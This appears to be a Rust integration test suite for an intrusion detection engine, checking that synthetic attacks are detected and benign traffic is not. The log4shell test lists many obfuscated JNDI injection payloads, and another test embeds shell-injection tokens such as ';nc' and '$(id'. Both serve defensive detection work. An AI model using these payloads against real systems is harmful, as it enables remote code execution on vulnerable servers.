//! Runs the synthetic attack capture through the full engine with the rules
//! shipped in `rules/` and checks that every scenario is detected — and that
//! benign traffic is not.

use ids_core::config::DetectConfig;
use ids_core::{Alert, Severity};
use ids_detect::{load_rules, Engine};
use ids_net::synth::{generate, SynthOptions};
use ids_net::{decode, AppLayer, LinkType, Packet, TcpFlags, Transport};
use std::collections::BTreeSet;
use std::path::PathBuf;

fn shipped_rules() -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../rules")
}

fn run(opts: &SynthOptions) -> Vec<Alert> {
    let cfg = DetectConfig::default();
    let rules = load_rules(&[shipped_rules()], &cfg.vars).expect("shipped rules compile");
    let mut engine = Engine::new(&cfg, rules).unwrap();
    let (frames, _) = generate(opts);
    let mut out = Vec::new();
    for (t, data) in frames {
        let ts = ids_core::util::secs_to_ts(t);
        let pkt = decode(LinkType::Ethernet, ts, &data, data.len()).expect("synthetic frames decode");
        engine.process_packet(&pkt, &mut out);
    }
    engine.flush(&mut out);
    out
}

#[test]
fn every_attack_scenario_is_detected() {
    let alerts = run(&SynthOptions::default());
    let ids: BTreeSet<&str> = alerts.iter().map(|a| a.rule_id.as_str()).collect();
    let expected = [
        // beacon
        "BHV-BEACON",
        // port scan + stealth scans
        "BHV-PORTSCAN",
        "NET-1001",
        "NET-1002",
        "NET-1003",
        // ssh brute force
        "BHV-BRUTEFORCE",
        // web attacks
        "NET-1004",
        "NET-1010",
        "NET-1011",
        "NET-1012",
        "NET-1013",
        "NET-1014",
        "NET-1015",
        "NET-1016",
        // dns tunnel
        "BHV-DNS-SUSPICIOUS",
        "BHV-DNS-TUNNEL",
        // post-exploitation
        "NET-1050",
        "NET-1052",
        "NET-1070",
        "NET-1071",
        // syn flood
        "BHV-SYNFLOOD",
        // exfiltration (anomaly)
        "ANOM-BYTES-OUT",
    ];
    let missing: Vec<_> = expected.iter().filter(|id| !ids.contains(*id)).collect();
    assert!(missing.is_empty(), "missing detections: {missing:?}\nall: {ids:?}");

    // Spot-check attribution.
    let find = |id: &str| alerts.iter().find(|a| a.rule_id == id).unwrap();
    assert_eq!(find("BHV-BEACON").src_ip.unwrap().to_string(), "10.0.0.25");
    // Named from the C2's DNS lookup at the start of the capture.
    assert_eq!(find("BHV-BEACON").dst_name.as_deref(), Some("telemetry.cdn-sync.example"));
    assert_eq!(find("BHV-PORTSCAN").src_ip.unwrap().to_string(), "10.0.0.66");
    assert_eq!(find("BHV-BRUTEFORCE").dst_port, Some(22));
    assert_eq!(find("ANOM-BYTES-OUT").src_ip.unwrap().to_string(), "10.0.0.27");
    assert_eq!(find("NET-1014").severity, Severity::Critical);
    assert_eq!(find("NET-1070").details["tls"]["sni"], "xmr-eu1.nanopool.org");
    let tunnel = find("NET-1071");
    assert_eq!(tunnel.details["tls"]["sni"], "silver-river-forms-tide.trycloudflare.com");
    assert!(tunnel.details["tls"]["ja4"].as_str().unwrap().starts_with("q13d"));

    // Alert volume stays reviewable: thresholds and cooldowns work.
    assert!(alerts.len() < 60, "too noisy: {} alerts", alerts.len());
}

#[test]
fn benign_traffic_raises_nothing() {
    let alerts = run(&SynthOptions { minutes: 90, attacks: false, ..Default::default() });
    assert!(alerts.is_empty(), "false positives: {:#?}", alerts.iter().map(|a| a.summary()).collect::<Vec<_>>());
}

/// Encrypted downloads contain every short byte sequence sooner or later, so
/// text patterns must not fire on binary data.
#[test]
fn shell_tokens_inside_encrypted_data_raise_nothing() {
    let cfg = DetectConfig::default();
    let mut engine = Engine::new(&cfg, load_rules(&[shipped_rules()], &cfg.vars).unwrap()).unwrap();
    let mut out = Vec::new();
    let mut tcp_seq = 1;
    for (i, token) in [&b"|id "[..], b"`sh+", b";nc\n", b"$(id\t"].into_iter().enumerate() {
        let noise: Vec<u8> = (0..700u32).map(|n| (n * 167 + 13) as u8 | 0x80).collect();
        let pkt = Packet {
            ts: ids_core::util::secs_to_ts(1_700_000_000.0 + i as f64 * 120.0),
            src_ip: "203.0.113.10".parse().unwrap(),
            dst_ip: "192.168.1.20".parse().unwrap(),
            transport: Transport::Tcp,
            src_port: 443,
            dst_port: 50_000,
            tcp_flags: TcpFlags(TcpFlags::ACK),
            tcp_seq,
            ttl: 60,
            wire_len: 1458,
            payload: [&noise[..], token, &noise[..]].concat(),
            payload_missing: 0,
            app: AppLayer::None,
        };
        tcp_seq += pkt.payload.len() as u32;
        engine.process_packet(&pkt, &mut out);
    }
    assert!(out.is_empty(), "false positives: {:#?}", out.iter().map(|a| a.summary()).collect::<Vec<_>>());
}

/// Alerts of the shipped rules for one TCP payload.
fn shipped_on(payload: &[u8]) -> Vec<String> {
    let set = load_rules(&[shipped_rules()], &DetectConfig::default().vars).unwrap();
    let mut engine = Engine::new(&DetectConfig::default(), set).unwrap();
    let base = tls_hello(0.0, "203.0.113.9", "10.0.0.10", ids_net::tls::build_client_hello(None, &[], 0));
    let p = Packet { dst_port: 9200, app: AppLayer::None, payload: payload.to_vec(), ..base };
    let mut out = Vec::new();
    engine.process_packet(&p, &mut out);
    out.into_iter().map(|a| a.rule_id).collect()
}

#[test]
fn log4shell_in_disguise() {
    let attacks = [
        r#"${jndi:ldap://e/a}"#,
        r#"${JnDi:ldap://e/a}"#,
        r#"${ jndi:ldap://e/a}"#,
        r#"${${lower:j}ndi:ldap://e/a}"#,
        r#"${${lower:j}${lower:n}di:ldap://e/a}"#,
        r#"${j${::-n}di:rmi://e/a}"#,
        r#"${jn${lower:d}i:ldap://e/a}"#,
        r#"${jnd${upper:i}:ldap://e/a}"#,
        r#"${jnd${upper:ı}:ldap://e/a}"#,
        r#"${${::-j}${::-n}${::-d}${::-i}:${::-l}${::-d}${::-a}${::-p}://e/a}"#,
        r#"${${::-j}ndi:rmi://e/a}"#,
        r#"${${env:NaN:-j}ndi${env:NaN:-:}${env:NaN:-l}dap${env:NaN:-:}//e/a}"#,
        r#"${${lower:jndi}:${lower:rmi}://e/a}"#,
        r#"${${lower:jn}di:ldap://e/a}"#,
        r#"${${lower:${lower:jndi}}:${lower:rmi}://e/a}"#,
        r#"${${lower:${upper:${lower:j}}}ndi:ldap://e/a}"#,
        r#"${j${k8s:k5:-ND}i${sd:k5:-:}ldap://e/a}"#,
        r#"${${date:'j'}${date:'n'}${date:'d'}${date:'i'}:ldap://e/a}"#,
        r#"${jndi${lower::}ldap://e/a}"#,
        r#"${j${}ndi:ldap://e/a}"#,
        r#"${${env:{:-j}ndi:ldap://e/a}"#,
        r#"${${::-{x}jndi:ldap://e/a}"#,
        r#"%24%7Bjndi:ldap://e/a%7D"#,
        r#"%24%7bjndi%3Aldap%3A%2F%2Fe%2Fa%7d"#,
        r#"$%7Bjndi:ldap://e/a}"#,
        r#"%24%7B%24%7Blower:j%7Dndi:ldap://e/a%7D"#,
        r#"%24%7B%24%7B::-j%7D%24%7B::-n%7D%24%7B::-d%7D%24%7B::-i%7D%3Aldap://e/a%7D"#,
    ];
    for a in attacks {
        for text in [a.to_string(), format!("GET /?x={a} HTTP/1.1\r\nHost: a\r\n\r\n")] {
            assert!(shipped_on(text.as_bytes()).contains(&"NET-1014".to_string()), "missed {text}");
        }
    }
    let harmless = [
        r#"echo ${HOME}/bin:${PATH}"#,
        r#"const s = `${name}: ${value}`;"#,
        r#"`${obj.join(",")} ${index}: done`"#,
        r#"${spring.datasource.url:jdbc:mysql://db/app}"#,
        r#"${jndi.properties}"#,
        r#"java:comp/env jndi:ldap is documented here"#,
        r#"${json}${node}${data}${id}: text"#,
        r#"${project.version}"#,
        r#"#{jndi:ldap}"#,
        r#"$(jndi:ldap)"#,
        r#"price=$5 {jndi: yes}"#,
        r#"a%24b=1&c%7Bd=jndi"#,
        r#""${jnd}i: x""#,
        r#"`${j}${n}${d}${i}: x`"#,
        r#"<a href="%24%7Bbase%7D">jndi: docs</a>"#,
        r#"$ { jndi:ldap }"#,
    ];
    for text in harmless {
        assert!(!shipped_on(text.as_bytes()).contains(&"NET-1014".to_string()), "false alarm for {text}");
    }
}

/// Each name is queried by a fresh source, so thresholds do not interfere.
fn dns_alerts(names: &[&str]) -> Vec<String> {
    let cfg = DetectConfig::default();
    let mut engine = Engine::new(&cfg, load_rules(&[shipped_rules()], &cfg.vars).unwrap()).unwrap();
    let mut out = Vec::new();
    for (i, name) in names.iter().enumerate() {
        let payload = ids_net::dns::build_query(1, name, 1);
        let pkt = Packet {
            ts: ids_core::util::secs_to_ts(1_700_000_000.0 + i as f64),
            src_ip: format!("192.168.1.{}", i + 10).parse().unwrap(),
            dst_ip: "192.168.1.1".parse().unwrap(),
            transport: Transport::Udp,
            src_port: 50_000,
            dst_port: 53,
            tcp_flags: TcpFlags::default(),
            tcp_seq: 0,
            ttl: 64,
            wire_len: 42 + payload.len(),
            app: AppLayer::Dns(ids_net::dns::parse(&payload).unwrap()),
            payload,
            payload_missing: 0,
        };
        engine.process_packet(&pkt, &mut out);
    }
    out.into_iter().map(|a| format!("{} {}", a.rule_id, a.details["dns"]["query"].as_str().unwrap_or(""))).collect()
}

#[test]
fn mining_pool_lookups_but_not_other_pools() {
    let benign =
        ["2.fedora.pool.ntp.org", "0.pool.ntp.org", "pool.example.com", "carpool.example.org", "sqlpool.db.local"];
    assert!(dns_alerts(&benign).is_empty(), "{:?}", dns_alerts(&benign));
    let mining = [
        "pool.supportxmr.com",
        "xmr-eu1.nanopool.org",
        "eth.2miners.com",
        "xmr.pool.minergate.com",
        "rvn-pool.example.net",
    ];
    assert_eq!(dns_alerts(&mining).len(), mining.len(), "{:?}", dns_alerts(&mining));
}

fn tls_hello(t: f64, src: &str, dst: &str, hello: Vec<u8>) -> Packet {
    let ids_net::tls::Parsed::Hello(h) = ids_net::tls::parse_client_hello(&hello) else { panic!("test hello parses") };
    Packet {
        ts: ids_core::util::secs_to_ts(1_700_000_000.0 + t),
        src_ip: src.parse().unwrap(),
        dst_ip: dst.parse().unwrap(),
        transport: Transport::Tcp,
        src_port: 50_000 + t as u16,
        dst_port: 443,
        tcp_flags: TcpFlags(TcpFlags::ACK | TcpFlags::PSH),
        tcp_seq: 1,
        ttl: 64,
        wire_len: 54 + hello.len(),
        payload: hello,
        payload_missing: 0,
        app: AppLayer::Tls(h),
    }
}

fn dns_answer(t: f64, client: &str, name: &str, addr: &str) -> Packet {
    let q = ids_net::dns::build_query(9, name, 1);
    let payload = ids_net::dns::build_response(&q, None, &[addr.parse().unwrap()], 60);
    Packet {
        ts: ids_core::util::secs_to_ts(1_700_000_000.0 + t),
        src_ip: "192.168.1.1".parse().unwrap(),
        dst_ip: client.parse().unwrap(),
        transport: Transport::Udp,
        src_port: 53,
        dst_port: 40_000,
        tcp_flags: TcpFlags::default(),
        tcp_seq: 0,
        ttl: 64,
        wire_len: 42 + payload.len(),
        app: AppLayer::Dns(ids_net::dns::parse(&payload).unwrap()),
        payload,
        payload_missing: 0,
    }
}

#[test]
fn encrypted_dns_is_flagged_and_alerts_name_their_destination() {
    let cfg = DetectConfig::default();
    let mut engine = Engine::new(&cfg, load_rules(&[shipped_rules()], &cfg.vars).unwrap()).unwrap();
    let mut out = Vec::new();
    let hello = |sni| ids_net::tls::build_client_hello(Some(sni), &[b"h2"], 0);
    // DNS over HTTPS, looked up first, so the alert names it from DNS too.
    engine.process_packet(&dns_answer(0.0, "192.168.1.20", "dns.google", "8.8.8.8"), &mut out);
    engine.process_packet(&tls_hello(1.0, "192.168.1.20", "8.8.8.8", hello("dns.google")), &mut out);
    engine.process_packet(
        &tls_hello(2.0, "192.168.1.21", "104.16.248.249", hello("mozilla.cloudflare-dns.com")),
        &mut out,
    );
    // Ordinary sites with similar names.
    for (i, sni) in ["www.google.com", "dns.google.example.com", "cloudflare-dns.com.evil.example"].iter().enumerate() {
        engine.process_packet(&tls_hello(3.0 + i as f64, "192.168.1.22", "93.184.216.34", hello(sni)), &mut out);
    }
    // DNS over TLS.
    let mut dot = tls_hello(10.0, "192.168.1.23", "9.9.9.9", hello("dns.quad9.net"));
    dot.dst_port = 853;
    engine.process_packet(&dot, &mut out);

    let got: Vec<String> = out
        .iter()
        .map(|a| format!("{} {} {}", a.rule_id, a.src_ip.unwrap(), a.dst_name.as_deref().unwrap_or("-")))
        .collect();
    assert_eq!(
        got,
        [
            "NET-1073 192.168.1.20 dns.google",
            "NET-1073 192.168.1.21 -",
            "NET-1073 192.168.1.23 -",
            "NET-1074 192.168.1.23 -"
        ]
    );
    assert!(out[0].summary().ends_with("192.168.1.20:50001 -> 8.8.8.8:443 (dns.google) [tcp]"), "{}", out[0].summary());
}

#[test]
fn threat_intel_lists_name_the_c2_and_ignore_home_ranges() {
    let dir = tempfile::tempdir().unwrap();
    let c2 = dir.path().join("c2.txt");
    // The synthetic beacon's address and domain (looked up as a subdomain),
    // and a bogon list whose private ranges cover every synthetic client.
    std::fs::write(&c2, "# test feed\n185.220.101.45\n0.0.0.0 cdn-sync.example\n").unwrap();
    let bogons = dir.path().join("bogons.txt");
    std::fs::write(&bogons, "10.0.0.0/8\n192.168.0.0/16\n").unwrap();
    let mut cfg = DetectConfig::default();
    for (name, path) in [("test-c2", &c2), ("bogons", &bogons)] {
        cfg.intel.lists.push(ids_core::config::IntelListConfig {
            name: name.into(),
            path: Some(path.clone()),
            url: None,
            severity: Severity::High,
        });
    }
    let rules = load_rules(&[shipped_rules()], &cfg.vars).unwrap();
    let mut engine = Engine::new(&cfg, rules).unwrap();
    assert_eq!(engine.intel().unwrap().len(), 4);
    let (frames, _) = generate(&SynthOptions::default());
    let mut out = Vec::new();
    for (t, data) in frames {
        let pkt = decode(LinkType::Ethernet, ids_core::util::secs_to_ts(t), &data, data.len()).unwrap();
        engine.process_packet(&pkt, &mut out);
    }
    let intel: Vec<String> = out
        .iter()
        .filter(|a| a.rule_id.starts_with("INTEL-"))
        .map(|a| {
            format!(
                "{} {} {} {} {}",
                a.rule_id,
                a.src_ip.unwrap(),
                a.details["intel"]["indicator"].as_str().unwrap(),
                a.details["intel"]["field"].as_str().unwrap(),
                a.dst_name.as_deref().unwrap_or("-")
            )
        })
        .collect();
    // Once each: the beacon reconnects every minute but alerts are
    // suppressed for an hour per host and indicator.
    assert_eq!(
        intel,
        [
            "INTEL-DOMAIN 10.0.0.25 cdn-sync.example dns.query -",
            "INTEL-IP 10.0.0.25 185.220.101.45 dst_ip telemetry.cdn-sync.example",
        ]
    );
    assert_eq!(engine.snapshot().alerts_by_detector["intel"], 2);
    assert_eq!(engine.snapshot().intel_indicators, 4);
}

#[test]
fn a_missing_local_intel_list_is_an_error() {
    let mut cfg = DetectConfig::default();
    cfg.intel.lists.push(ids_core::config::IntelListConfig {
        name: "gone".into(),
        path: Some("/nonexistent/list.txt".into()),
        url: None,
        severity: Severity::High,
    });
    let err = Engine::new(&cfg, load_rules(&[shipped_rules()], &cfg.vars).unwrap()).err().unwrap();
    assert!(err.to_string().contains("intel list gone"), "{err}");
}

/// Runs the default synthetic attacks with `toml` as the configuration.
fn run_with(toml: &str) -> (Vec<Alert>, ids_detect::EngineSnapshot) {
    let cfg = toml::from_str::<ids_core::Config>(toml).unwrap().detect;
    let mut engine = Engine::new(&cfg, load_rules(&[shipped_rules()], &cfg.vars).unwrap()).unwrap();
    let mut out = Vec::new();
    for (t, data) in generate(&SynthOptions::default()).0 {
        let pkt = decode(LinkType::Ethernet, ids_core::util::secs_to_ts(t), &data, data.len()).unwrap();
        engine.process_packet(&pkt, &mut out);
    }
    engine.flush(&mut out);
    (out, engine.snapshot())
}

#[test]
fn suppressions_silence_only_what_they_name() {
    let key = |a: &Alert| (a.rule_id.clone(), a.src_ip, a.dst_ip);
    let (all, snap) = run_with("");
    assert_eq!(snap.suppressed, 0);
    let (got, snap) = run_with(
        r#"
        [[detect.suppress]]
        rules = ["BHV-BEACON", "ANOM-*"]
        [[detect.suppress]]
        rules = ["NET-1001"]
        src = ["192.0.2.255"]
        "#,
    );
    let gone = |id: &str| id == "BHV-BEACON" || id.starts_with("ANOM-");
    let want: Vec<_> = all.iter().filter(|a| !gone(&a.rule_id)).map(key).collect();
    assert_eq!(got.iter().map(key).collect::<Vec<_>>(), want);
    assert_eq!(snap.suppressed as usize, all.len() - got.len());
    // The statistics agree with what came out.
    assert_eq!(snap.alerts as usize, got.len());
    assert_eq!(snap.alerts_by_detector.values().sum::<u64>() as usize, got.len());
}

#[test]
fn suppressions_on_names_apply_once_alerts_are_named() {
    let cfg = toml::from_str::<ids_core::Config>(
        r#"
        [[detect.suppress]]
        k8s = { namespace = ["kube-system"] }
        "#,
    )
    .unwrap()
    .detect;
    let mut engine = Engine::new(&cfg, load_rules(&[shipped_rules()], &cfg.vars).unwrap()).unwrap();
    let mut a = Alert::new(
        ids_core::AlertSource::Network,
        ids_core::DetectionKind::Signature,
        ids_core::Severity::Low,
        "NET-2001",
        "t",
    );
    assert!(!engine.suppressed_once_named(&a), "not named");
    a.src_k8s = Some(ids_core::K8sEndpoint { namespace: "kube-system".into(), ..Default::default() });
    assert!(engine.suppressed_once_named(&a));
    assert_eq!(engine.snapshot().suppressed, 1);
}

#[test]
fn a_sweep_at_the_end_of_a_capture_is_reported() {
    let run = |toml: &str| {
        let cfg = toml::from_str::<ids_core::Config>(toml).unwrap().detect;
        let mut engine = Engine::new(&cfg, load_rules(&[shipped_rules()], &cfg.vars).unwrap()).unwrap();
        let packet = |src: &str, dst: &str, transport, dst_port, app, t: f64| Packet {
            ts: ids_core::util::secs_to_ts(1_767_225_600.0 + t),
            src_ip: src.parse().unwrap(),
            dst_ip: dst.parse().unwrap(),
            transport,
            src_port: 53,
            dst_port,
            tcp_flags: TcpFlags(TcpFlags::SYN),
            tcp_seq: 0,
            ttl: 64,
            wire_len: 60,
            payload: vec![],
            payload_missing: 0,
            app,
        };
        // The sweep reaches its threshold on a host that was looked up.
        let query = ids_net::dns::build_query(1, "files.example", 1);
        let answer = ids_net::dns::build_response(&query, None, &["10.0.1.25".parse().unwrap()], 60);
        let dns = AppLayer::Dns(ids_net::dns::parse(&answer).unwrap());
        let mut out = Vec::new();
        engine.process_packet(&packet("10.0.0.2", "10.0.0.66", Transport::Udp, 40_000, dns, 0.0), &mut out);
        for i in 1..=30 {
            let dst = format!("10.0.1.{i}");
            let syn = packet("10.0.0.66", &dst, Transport::Tcp, 8445, AppLayer::None, 1.0 + f64::from(i) * 0.001);
            engine.process_packet(&syn, &mut out);
        }
        assert!(out.is_empty(), "{out:#?}");
        engine.flush(&mut out);
        (out, engine.snapshot())
    };
    let (alerts, snap) = run("");
    assert_eq!(alerts.len(), 1, "{alerts:#?}");
    assert_eq!(alerts[0].rule_id, "BHV-HOSTSWEEP");
    assert_eq!(alerts[0].dst_name.as_deref(), Some("files.example"));
    assert_eq!((snap.alerts, snap.alerts_by_detector["portscan"]), (1, 1));
    let (alerts, snap) = run("[[detect.suppress]]\nrules = [\"BHV-HOSTSWEEP\"]\n");
    assert!(alerts.is_empty());
    assert_eq!((snap.alerts, snap.suppressed), (0, 1));
}

fn failed_login(src: &str, t: f64) -> ids_core::HostEvent {
    ids_core::HostEvent::Auth {
        ts: ids_core::util::secs_to_ts(t),
        service: "sshd".into(),
        outcome: ids_core::AuthOutcome::Failure,
        user: Some("root".into()),
        src_ip: Some(src.parse().unwrap()),
        line: String::new(),
    }
}

/// An engine whose only rule alerts once an hour, across all sources.
fn hourly_rule(suppress: &str) -> (Engine, impl Fn(u32) -> ids_detect::RuleSet) {
    let cfg = toml::from_str::<ids_core::Config>(suppress).unwrap().detect;
    let rules = |seconds: u32| {
        let dir = tempfile::tempdir().unwrap();
        let yaml = format!(
            "- {{ id: T-1, title: t, host: {{ event: auth, match: {{ outcome: failure }} }}, \
             threshold: {{ count: 1, seconds: {seconds}, track: by_rule, type: limit }} }}"
        );
        std::fs::write(dir.path().join("r.yaml"), yaml).unwrap();
        load_rules(&[dir.path().to_path_buf()], &Default::default()).unwrap()
    };
    (Engine::new(&cfg, rules(3600)).unwrap(), rules)
}

#[test]
fn a_suppressed_source_does_not_use_up_a_shared_limit() {
    let (mut engine, _) = hourly_rule("[[detect.suppress]]\nrules = [\"T-1\"]\nsrc = [\"10.0.0.1\"]");
    let mut out = Vec::new();
    engine.process_host_event(&failed_login("10.0.0.1", 1000.0), &mut out);
    assert!(out.is_empty());
    engine.process_host_event(&failed_login("10.0.0.2", 1001.0), &mut out);
    assert_eq!(out.len(), 1, "the other source still alerts");
}

#[test]
fn reloading_keeps_the_limits_of_unchanged_rules() {
    let (mut engine, rules) = hourly_rule("");
    let fires = |engine: &mut Engine, t| {
        let mut out = Vec::new();
        engine.process_host_event(&failed_login("10.0.0.1", t), &mut out);
        out.len()
    };
    assert_eq!(fires(&mut engine, 1000.0), 1);
    engine.replace_rules(rules(3600));
    assert_eq!(fires(&mut engine, 1001.0), 0, "same threshold: still limited");
    engine.replace_rules(rules(1800));
    assert_eq!(fires(&mut engine, 1002.0), 1, "new threshold: starts afresh");
}

#[test]
fn technique_tags_are_well_formed() {
    let cfg = DetectConfig::default();
    let rules = load_rules(&[shipped_rules()], &cfg.vars).unwrap();
    let from_rules = rules.net.iter().map(|r| &r.meta).chain(rules.host.iter().map(|r| &r.meta));
    let tags: Vec<String> = from_rules
        .flat_map(|m| m.tags.clone())
        .chain(run(&SynthOptions::default()).into_iter().flat_map(|a| a.tags))
        .filter(|t| t.starts_with('T'))
        .collect();
    assert!(tags.iter().any(|t| t == "T1046"));
    let digits = |s: &str, n| s.len() == n && s.bytes().all(|b| b.is_ascii_digit());
    for t in &tags {
        let (id, sub) = t[1..].split_once('.').map_or((&t[1..], None), |(a, b)| (a, Some(b)));
        assert!(digits(id, 4) && sub.is_none_or(|s| digits(s, 3)), "malformed technique id {t}");
    }
}
